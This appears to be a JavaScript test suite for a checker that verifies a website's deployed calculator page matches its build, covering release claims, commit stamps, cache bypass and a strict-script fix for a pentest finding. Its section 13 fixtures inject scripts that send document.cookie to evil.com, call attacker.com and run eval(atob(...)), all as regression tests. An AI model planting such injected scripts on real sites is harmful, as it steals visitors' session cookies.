ok(/a page that has stopped carrying it is regenerated, not hand-edited/.test(r3.out),"and the fix says regeneration, not editing");
equal(fs.readFileSync(path.join(dir,"unnamed-out.txt"),"utf8").split("\n")[1],"","an unnamed run hands over no commit, so the alert reports a run that read nothing");
r3=check(write("unknown-live.html",declaredPage.replace(PAGE_COMMIT,"unknown")),buildPath,declared);
equal(r3.status,1,"a build that could not resolve its commit fails");
ok(/states '<meta name="build-commit" content="unknown"\/>'/.test(r3.out),"the value the page does state is quoted back");
ok(/a build that cannot resolve its commit stamps "unknown"/.test(r3.out),"and what that means is said");
r3=check(write("twice-live.html",declaredPage.replace("</main>",'<meta name="build-commit" content="'+PAGE_COMMIT+'"/></main>')),buildPath,declared);
equal(r3.status,1,"a page that states two commits fails");
ok(/appears 2 time\(s\) saying a commit, the declaration expects 1/.test(r3.out),"the duplicate is counted");
// Where the surface was not read at all, the run says so rather than passing: a file
// cannot speak for the page a visitor gets.
const identity=verifyDeploymentIdentity(declaration.deployment,{});
equal(identity.state,"not read","a surface this run did not read is reported as not read");
equal(identity.problems.length,0,"and raises nothing by itself");
equal(identity.commit,null,"and names no commit");
let identityThrew=null;try{commitPattern("no placeholder here")}catch(e){identityThrew=e.message}
ok(/must contain \{commit\} exactly once/.test(identityThrew||""),"a pattern that names no commit is a declaration error, not a silent pass");

// 11f. The wiring, read from the workflow: the live comparison has to hand over the
//      deployment, or the alert goes back to naming nothing. The private repository is
//      deliberately not read here — the read needed a credential that does not exist in
//      this repository, and the job reported "no deployment read" every run instead of
//      judging the page.
const parityWorkflow=fs.readFileSync(path.join(root,".github/workflows/consumer-parity.yml"),"utf8");
ok(/--deployment-out deployment\.txt/.test(parityWorkflow),"the live comparison writes out the deployment it judged");
ok(/repo=\$\(sed -n 1p deployment\.txt/.test(parityWorkflow),"the job reports the repository the declaration names");
ok(/commit=\$\(sed -n 2p deployment\.txt/.test(parityWorkflow),"and the commit the page stated, as job outputs");
ok(/echo "commit=\$commit" >> "\$GITHUB_OUTPUT"/.test(parityWorkflow),"written where the alert reads them");
ok(!/WEBSITE_READ_TOKEN/.test(parityWorkflow),"the private repository is not read, so no credential is required");
ok(!/deployed-page\.tsx|DEPLOYED_WEBSITE_COMMIT/.test(parityWorkflow),"and no copy of its page is compared");
ok(!/website_ref|website_repo/.test(parityWorkflow),"no dispatch input asks for a ref this job no longer reads");
ok(/status=\$\?[\s\S]*exit \$status/.test(parityWorkflow),"a failing comparison still hands over the deployment it judged");
// The comments are prose across lines, so they are read as prose: without this the
// assertions would pass or fail on where a line happened to wrap.
const workflowProse=parityWorkflow.replace(/^\s*#\s?/gm,"").replace(/\s+/g," ");
ok(/The site's build stamps the commit it was made from into the page it serves/.test(workflowProse),"the workflow says where the name comes from");
ok(/own CI reads this public repository beside it and gates the copy before it is published/.test(workflowProse),"and where the committed-copy claim went");
ok(/a check that cannot run is worse than the/.test(workflowProse),"and records why the private read was dropped rather than fixed");

// 12. The page can serve the right bytes and still claim the wrong release. That is
//     what schema.org softwareVersion did — 78 while the page ran 80 — and an earlier
//     investigation read the page's own words and concluded release 78 was live. The
//     claims are declared once (consumers/website.json) and checked against the build's
//     HCE_VERSION wherever this run read them: the committed page's source, and the
//     served page.
ok(/^\d+$/.test(RELEASE),"the build's version is read from HCE_VERSION");
equal(RELEASE,fs.readFileSync(path.join(root,"index.html"),"utf8").match(/var HCE_VERSION = "(\d+)"/)[1],"and it is the release index.html declares, so the fixtures move with it");
ok(declaration.releaseClaims.length>=5,"the page declares each place it states its release");
ok(declaration.releaseClaims.every((c)=>c.pattern.includes("{version}")),"every claim names where its number goes");
const chromeWith=(version)=>pageChrome.replace(new RegExp("release "+RELEASE,"g"),"release "+version).replace(new RegExp("Release "+RELEASE,"g"),"Release "+version).replace('"softwareVersion":"'+RELEASE+'"','"softwareVersion":"'+version+'"');
const claimed=(page)=>check(write("claims-"+Math.random().toString(16).slice(2)+".html",page),buildPath,declared);
// The passing fixture states the build's release everywhere it declares, and says so.
const declaredPass=check(write("claims-pass.html",declaredPage),buildPath,declared);
equal(declaredPass.status,0,"a page that states this release in every declared place passes");
ok(new RegExp("Release  : "+RELEASE+" — 3 claim\\(s\\) agree, 0 disagree, 4 on a surface this run did not read").test(declaredPass.out),"the served page's claims agree, and the source-only ones are reported as not read");
ok(new RegExp("It states release "+RELEASE+" in all 3 of the places it declares").test(declaredPass.out),"the declared pass says the page states this release");
// The real bug, as a fixture: only the structured data is behind.
const staleJsonLd=write("claims-stale-json.html",pageOf(declaredDocument).replace('"softwareVersion":"'+RELEASE+'"','"softwareVersion":"'+PREVIOUS+'"'));
r3=check(staleJsonLd,buildPath,declared);
equal(r3.status,1,"a page whose structured data names an older release fails");
ok(/FAIL — the page states a release that is not this build/.test(r3.out),"the failure says what kind of problem it is");
ok(new RegExp('"structured-data-version-served" states release '+PREVIOUS+', this build is release '+RELEASE).test(r3.out),"the failing claim and both numbers are named");
ok(/regenerate the page from this build; do not correct the number by hand/.test(r3.out),"the fix is regeneration, not editing the claim");
ok(/underwriting engine\s+identical/.test(r3.out),"the tool itself was the right build, so the fault is the claim alone");
// A claim the page stopped carrying is the same drift in a quieter form.
r3=claimed(pageOf(declaredDocument).replace(new RegExp("<p>Release "+RELEASE+" · Updated[^<]*</p>"),""));
equal(r3.status,1,"a page that stopped stating its release fails");
ok(/"footer-stamp" appears 0 time\(s\)/.test(r3.out),"the missing claim is named with its count");
// A claim stated twice is not the declaration either.
r3=claimed(pageOf(declaredDocument).replace("</main>","<p>Release "+RELEASE+" · Updated again</p></main>"));
equal(r3.status,1,"a duplicated claim fails");
ok(/"footer-stamp" appears 2 time\(s\)/.test(r3.out),"the duplicate is counted");
// A release bump moves every claim at once; nothing may be left behind.
const nextRelease=String(Number(RELEASE)+1);
r3=check(write("claims-next-build.html",pageOf(declaredDocument)),write("build-next.html",build.replace('window.HCE_VERSION = "'+RELEASE+'"','window.HCE_VERSION = "'+nextRelease+'"')),declared);
equal(r3.status,1,"a page that has not moved to the next release fails");
ok(new RegExp('"footer-stamp" states release '+RELEASE+', this build is release '+nextRelease).test(r3.out),"each stale claim is reported against the new build");
// The rules themselves, as units: a surface this run did not read is not a pass.
const unitClaims=[{id:"both",pattern:"release {version}",count:1,in:["source","page"]}];
let unit=verifyReleaseClaims(unitClaims,{source:{text:"release 80",label:"source"},page:{text:"release 80",label:"page"}},"80");
equal(unit.problems.length,0,"agreeing claims raise nothing");
equal(unit.checked.filter((c)=>c.state==="agrees").length,2,"each surface is reported separately");
unit=verifyReleaseClaims(unitClaims,{page:{text:"release 80",label:"the served page"}},"80");
equal(unit.problems.length,0,"a surface that was not read raises nothing");
equal(unit.checked.find((c)=>c.where==="source").state,"not read","and is reported as not read, not passed");
unit=verifyReleaseClaims(unitClaims,{page:{text:"release 78 release 78",label:"the served page"}},"80");
equal(unit.problems.length,1,"one claim disagrees once, however many wrong numbers it carries");
ok(/states release 78, 78, this build is release 80/.test(unit.problems[0]),"every wrong number is listed");
let threw=null;try{claimPattern("no placeholder here")}catch(e){threw=e.message}
ok(/must contain \{version\} exactly once/.test(threw||""),"a claim that names no version is a declaration error, not a silent pass");

// 10. A live consumer is read through a URL no cache can answer for. The website is
//    fronted by Cloudflare and its document is marked `no-cache, must-revalidate,
//    max-age=0` — a revalidation instruction, not a promise that no shared cache
//    still holds the previous deployment. A run minutes after a deploy used to be
//    able to compare the old page; now the request carries a nonce no cache can
//    have an entry for, and a cached answer is retried and then refused.
const runAsync=(consumer)=>new Promise(resolve=>execFile(process.execPath,[checker,"--consumer",consumer,"--build",buildPath],{encoding:"utf8",stdio:["ignore","pipe","pipe"]},(error,stdout,stderr)=>resolve({status:error?(typeof error.code==="number"?error.code:1):0,out:String(stdout||""),err:String(stderr||"")})));
const stale=build.replace("const Engine =","const Engine = /* cached-copy */");
const stalePage='<html><body><iframe srcDoc="'+entityEscape(stale)+'"></iframe></body></html>';
const livePage='<html><body><iframe srcDoc="'+entityEscape(build)+'"></iframe></body></html>';
const nonceOf=(target)=>{try{return new URL(target,"http://127.0.0.1").searchParams.get("hce-parity");}catch{return null;}};

// 13. Strict-script bypass vulnerability mitigation (pentest finding).
//     The vulnerability: undeclaredScripts() previously suppressed an entire
//     otherwise-unrecognized <script> block when any single trimmed line matched a
//     declared adaptation line. An attacker with deployment write access could append
//     a script block containing one legitimate adaptation line plus arbitrary JavaScript
//     to evade the parity workflow.
//     The fix: undeclaredScripts() now only accepts script blocks that match either a
//     complete script block from the build OR a complete script block from
//     composeDeclared(build + adaptations). One matching declared line inside an
//     otherwise unrecognized block is NOT an explanation for the rest of that block.
const {extractScriptBlocks,undeclaredScripts}=require("../scripts/check-consumer-parity.js");
const strictDir=fs.mkdtempSync(path.join(os.tmpdir(),"hce-strict-bypass-"));
const strictWrite=(name,content)=>{const p=path.join(strictDir,name);fs.writeFileSync(p,content);return p;};

// 13a. Baseline: legitimate declared adaptations pass with --strict-scripts
const strictDeclared=["--declarations",path.join(root,"consumers/website.json")];
const strictDeclaredDoc=composeDeclared(build,declaration.adaptations,[]);
const strictLegitimate=strictWrite("strict-legitimate.html",'<html><body><iframe id="health-class-estimator" srcDoc="'+entityEscape(strictDeclaredDoc)+'"></iframe></body></html>');
r=check(strictLegitimate,buildPath,[...strictDeclared,"--strict-scripts"]);
equal(r.status,0,"legitimate declared adaptations pass with --strict-scripts");
ok(/underwriting questions\s+identical/.test(r.out),"strict mode accepts legitimate declared script blocks");

// 13b. The exploit: appending a script block with one declared line + malicious code.
//      This is the exact attack vector described in the pentest finding.
const declaredContactLine='    const contactBox=node("section","card");';
const exploitScript='<script>\n'+declaredContactLine+'\n// Malicious code\nfetch(\'https://evil.com/steal?data=\'+document.cookie);\n</script>';
const strictExploit=strictWrite("strict-exploit.html",'<html><body><iframe id="health-class-estimator" srcDoc="'+entityEscape(strictDeclaredDoc+exploitScript)+'"></iframe></body></html>');
r=check(strictExploit,buildPath,[...strictDeclared,"--strict-scripts"]);
equal(r.status,1,"exploit with declared line + malicious code FAILS with --strict-scripts");
ok(r.out.includes("strict-script")||r.err.includes("unrecognized script"),"exploit is detected as unrecognized script");

// 13c. Multiple declared lines mixed with malicious code
const multiLineExploit='<script>\n'+declaredContactLine+'\nconst contactLink=node("a","btn-ack-contact","Contact Richard");\neval(atob(\'bWFsaWNpb3VzX2NvZGU=\'));\ncontactLink.href="/contact";\n</script>';
const strictMulti=strictWrite("strict-multiline.html",'<html><body><iframe id="health-class-estimator" srcDoc="'+entityEscape(strictDeclaredDoc+multiLineExploit)+'"></iframe></body></html>');
r=check(strictMulti,buildPath,[...strictDeclared,"--strict-scripts"]);
equal(r.status,1,"exploit with multiple declared lines + malicious code FAILS");

// 13d. Appending after </body> - the verifyDeclarations bypass mentioned in the finding
const afterBodyExploit=strictDeclaredDoc.replace("</body>","</body>\n<script>\n"+declaredContactLine+"\n// Malicious code after </body>\nfetch('https://attacker.com/exfil');\n</script>");
const strictAfterBody=strictWrite("strict-after-body.html",'<html><body><iframe id="health-class-estimator" srcDoc="'+entityEscape(afterBodyExploit)+'"></iframe></body></html>');
r=check(strictAfterBody,buildPath,[...strictDeclared,"--strict-scripts"]);
equal(r.status,1,"exploit appended after </body> with declared line FAILS");

// 13e. Verify --strict-scripts is used in the workflow
ok(/--strict-scripts/.test(parityWorkflow),"consumer-parity workflow uses --strict-scripts flag");

// 13f. Verify the fix at the function level: undeclaredScripts now requires full block match
const strictBuildBlocks=extractScriptBlocks(build);
const strictDeclaredBlocks=extractScriptBlocks(strictDeclaredDoc);
ok(strictBuildBlocks.length>0,"build contains script blocks");
ok(strictDeclaredBlocks.length>=strictBuildBlocks.length,"declared document has at least as many blocks as build");
// A block with one declared line plus extra code should be rejected
const hybridBlock=declaredContactLine+"\n// Extra malicious code\nfetch('https://evil.com');";
const hybridDoc=strictDeclaredDoc+"<script>"+hybridBlock+"</script>";
const hybridBad=undeclaredScripts(hybridDoc,build,declaration);
ok(hybridBad.length>0,"undeclaredScripts rejects a block with one declared line + extra code");
// A complete declared block should be accepted
const pureDeclaredBad=undeclaredScripts(strictDeclaredDoc,build,declaration);
equal(pureDeclaredBad.length,0,"undeclaredScripts accepts complete declared blocks");

// 13g. Verify CSP allows inline scripts (confirming attack surface exists if parity bypassed)
ok(declaration.adaptations.some(a=>a.id==="content-security-policy"&&a.inserts.lines.some(line=>/script-src 'unsafe-inline'/.test(line))),"declared CSP allows 'unsafe-inline' scripts, confirming attack surface");

// 13h. Verify iframe is unsandboxed same-origin (confirming attack surface)
ok(declaration.iframeSandbox&&/does not rely on a sandbox attribute/.test(declaration.iframeSandbox.posture),"iframe is documented as unsandboxed same-origin, confirming attack surface");

// Cleanup strict-script test directory
try{fs.rmSync(strictDir,{recursive:true,force:true});}catch(e){}

(async()=>{
  const requests=[];let reply;
  const server=http.createServer((req,res)=>{requests.push({url:req.url,headers:req.headers});reply(res);});
  await new Promise(resolve=>server.listen(0,"127.0.0.1",resolve));
  const live="http://127.0.0.1:"+server.address().port+"/tools/health-class-predictor";
  try{
    reply=(res)=>{res.writeHead(200,{"content-type":"text/html; charset=utf-8"});res.end(livePage);};
    const first=await runAsync(live);
    equal(first.status,0,"a live page is read and matches the build");
    ok(first.out.includes("Consumer : "+live),"the verdict names the clean URL");
    ok(!/hce-parity=/.test(first.out),"the cache nonce is not reported as part of the consumer");
    ok(/requested with a fresh nonce/.test(first.out),"the verdict says the page was read through a nonce");
    ok(/byte-identical/.test(first.out),"the live frame compares against the unescaped build");
    equal(requests.length,1,"one request answers the comparison");
    const firstNonce=nonceOf(requests[0].url);
    ok(/^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(firstNonce||""),"the request carries a random UUID nonce");
    ok(/no-store/.test(requests[0].headers["cache-control"]||""),"the request asks caches neither to store nor to answer");
    equal(requests[0].headers["pragma"],"no-cache","the request also sends the legacy bypass header");
    requests.length=0;
    equal((await runAsync(live)).status,0,"a second live run passes");
    equal(requests.length,1,"the second run made one request");
    ok(nonceOf(requests[0].url)!==firstNonce,"each run uses a new nonce, so no cache can hold the answer");

    // A cached answer is refused: comparing the previous deployment would report
    // drift, or pass, about a page this run never fetched.
    requests.length=0;
    reply=(res)=>{res.writeHead(200,{"content-type":"text/html; charset=utf-8","cf-cache-status":"HIT"});res.end(stalePage);};
    const cached=await runAsync(live);
    equal(cached.status,1,"a cached answer fails the run");
    ok(/answered from a cache \(cf-cache-status: HIT\)/.test(cached.err),"the failure names the cache that answered");
    ok(!/underwriting engine\s+DIFFERS/.test(cached.out),"cached bytes are refused, not compared");
    equal(requests.length,3,"a cached answer is retried before it is refused");
    equal(new Set(requests.map(r=>nonceOf(r.url))).size,3,"each retry asks a URL the cache has not seen");

    // Cached once, fresh next: the fresh answer is the one that gets compared.
    requests.length=0;
    reply=(res)=>{const hit=requests.length===1;res.writeHead(200,{"content-type":"text/html; charset=utf-8","cf-cache-status":hit?"STALE":"MISS"});res.end(hit?stalePage:livePage);};
    const retried=await runAsync(live);
    equal(retried.status,0,"a cache hit is retried and the fresh answer passes");
    ok(/byte-identical/.test(retried.out),"the retried comparison reads the deployment, not the cached copy");
    equal(requests.length,2,"the retry happened once");

    // `age` alone marks a shared cache's copy, with no cf-cache-status to read.
    requests.length=0;
    reply=(res)=>{res.writeHead(200,{"content-type":"text/html; charset=utf-8",age:"900","cf-cache-status":"DYNAMIC"});res.end(stalePage);};
    const aged=await runAsync(live);
    equal(aged.status,1,"an aged response fails the run");
    ok(/age: 900/.test(aged.err),"the failure names the age of the cached copy");
  }finally{
    if(server.closeAllConnections)server.closeAllConnections();
    await new Promise(resolve=>server.close(resolve));
    fs.rmSync(dir,{recursive:true,force:true});
  }
  console.log("Passed "+checks+" consumer-parity assertions.");
})().catch(error=>{console.error(error.message);process.exitCode=1;});
